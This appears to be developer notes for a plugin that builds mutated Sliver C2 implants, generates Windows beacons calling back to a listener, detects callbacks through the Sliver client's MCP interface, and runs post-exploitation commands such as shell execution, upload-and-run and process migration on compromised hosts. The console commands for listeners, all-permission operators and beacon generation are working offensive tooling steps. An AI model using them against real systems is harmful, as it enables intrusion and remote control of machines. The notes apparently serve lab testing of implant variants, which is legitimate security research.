# Sliver integration notes

Tested against Sliver `v1.7.9` (`6cf3ad78bdc6eed799186194e6f4e6fd662dcd8c`).

## Why an external builder

The Sliver server does **not** compile implant source from the filesystem at
request time. `implant/implant.go` embeds the entire `implant/**` tree and
vendor directory into the server binary (`//go:embed`), and
`server/generate` renders the implant from that embedded `implant.FS`. Editing
`implant/...` in the source repo only changes beacons once a generator built
from that source is used.

MutaGen-ICE's plugin solves this without restarting the live C2 server:

1. Compile `plugin/sliver/sliver_builder.go` inside the candidate Sliver
   worktree with tags `go_sqlite,server`. This produces a small server binary
   embedding the candidate `implant.FS`.
2. Run it as an external builder. It opens an authenticated mTLS gRPC
   connection using the operator config, registers via `BuilderRegister`, and
   handles `external-build` events.
3. It calls `GenerateExternal` (server allocates cryptographic keys, implant
   build record, C2 config), then compiles locally with
   `generate.SliverExecutable` (candidate embedded source), uploads with
   `GenerateExternalSaveBuild`, and triggers `external-build-completed`.
4. The resulting beacon executable is written locally to `--out`.

This mirrors `sliver-server builder`, but is one-shot and avoids
`assets.Setup(true, ...)` unpacking the Go/Zig toolchain on every invocation.
The builder uses an isolated `SLIVER_ROOT_DIR` (with `go`/`zig` symlinked to
the live server root) because importing `server/generate` pulls in
`server/db`, whose package init opens/migrates SQLite.

## Server setup (proven test configuration)

In the Sliver server console:

```text
http --lhost 192.168.88.13 --lport 8080 --domain dev2.lan
multiplayer --lhost 127.0.0.1 --lport 31337
new-operator --name mutagen --lhost 127.0.0.1 --lport 31337 --permissions all --save /home/dobin/.sliver-client/configs/mutagen.cfg
```

Manual beacon test command (same as the plugin generates):

```text
generate beacon --http "192.168.88.13:8080?force-http=true" --os windows --arch amd64 --seconds 1 --jitter 1
```

Both listener jobs are persisted to Sliver's SQLite DB
(`listener_jobs`/HTTP listener tables) and restarted by `StartPersistentJobs`
when the server starts again.

## HTTP C2 URL parsing

`ParseHTTPc2` in the Sliver client prepends `https://` to a bare
`host:port` string; the implant query option `force-http=true` makes the
beacon use plain HTTP. The plugin's Go builder reproduces this parsing and
passes the URL through as `ImplantConfig.C2` (`ImplantC2.URL`).

Beacon config defaults matching the Sliver CLI:

| Field | Default |
| --- | --- |
| `IsBeacon` | `true` |
| `BeaconInterval` | `--seconds` (default 60s; plugin builder minimum 1s; Sliver CLI minimum 5s) |
| `BeaconJitter` | `--jitter` seconds (default 30s; example config uses 1s) |
| `ObfuscateSymbols` | `true` unless `--skip-symbols` or `--debug` |
| `TemplateName` | `sliver` |
| `ReconnectInterval` / `PollTimeout` | 60s / 360s |
| `MaxConnectionErrors` | 1000 |
| `HTTPC2ConfigName` | `default` |

## Callback detection

Sliver exposes sessions/beacons over its multiplayer gRPC API
(`GetSessions`, `GetBeacons`). The plugin uses the Sliver client's built-in
MCP stdio bridge:

```text
sliver-client --config ~/.sliver-client/configs/mutagen.cfg mcp
```

JSON-RPC over newline-delimited JSON on stdin/stdout:

```json
{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"mutagen-ice","version":"1.0"}}}
{"jsonrpc":"2.0","method":"notifications/initialized","params":{}}
{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"list_sessions_and_beacons","arguments":{}}}
```

The tool returns `structuredContent`:

```json
{
  "sessions": [{"id": "...", "name": "...", "hostname": "...", "username": "...", "is_dead": false, "...": "..."}],
  "sessions_count": 0,
  "beacons": [{"id": "...", "name": "...", "hostname": "...", "is_dead": false, "...": "..."}],
  "beacons_count": 1
}
```

`callback.py` keeps one MCP process alive, filters out `is_dead` entries, and
returns each item with `id` set to the Sliver UUID and `kind` =
`session|beacon`. No cryptographic material is included in the MCP payload.


## Scenario command execution

`c2_scenarios` commands are run by `callback.py` through the Sliver client
console in non-interactive mode with a temporary `--rc` script:

```text
sliver-client --config ~/.sliver-client/configs/mutagen.cfg console --rc <script>
```

Each script starts with `use <session-or-beacon-id>`. Session commands block
and print their result. Beacon commands return a `Tasked beacon <name>
(<task-id-prefix>)` line; the plugin polls `tasks fetch <task-id-prefix>` and
reads the rendered task response until the task state is `Completed` (or
`Failed`/`Canceled`).

Command verbs:

- `shell <command...>`: sessions use the interactive `shell --no-pty` command
  with command/exit input and a unique completion marker on stdin. Beacons use
  `execute <shell> -- /c <command>` because Sliver's `shell` command is
  session-only.
- `execute <program> [options] [-- args...]`: runs `execute` with output capture
  enabled by default.
- `run <local-file> [args...]`: `upload -o <local-file> <upload_dir>/<basename>`
  followed by `execute <remote-path> [-- args...]`.
- `migrate <pid|process-name>`: `migrate -p <pid>` or `migrate -n <name>` plus
  `--shellcode-encoder none` (unless specified), avoiding Sliver's interactive
  shellcode-encoder selection prompt.
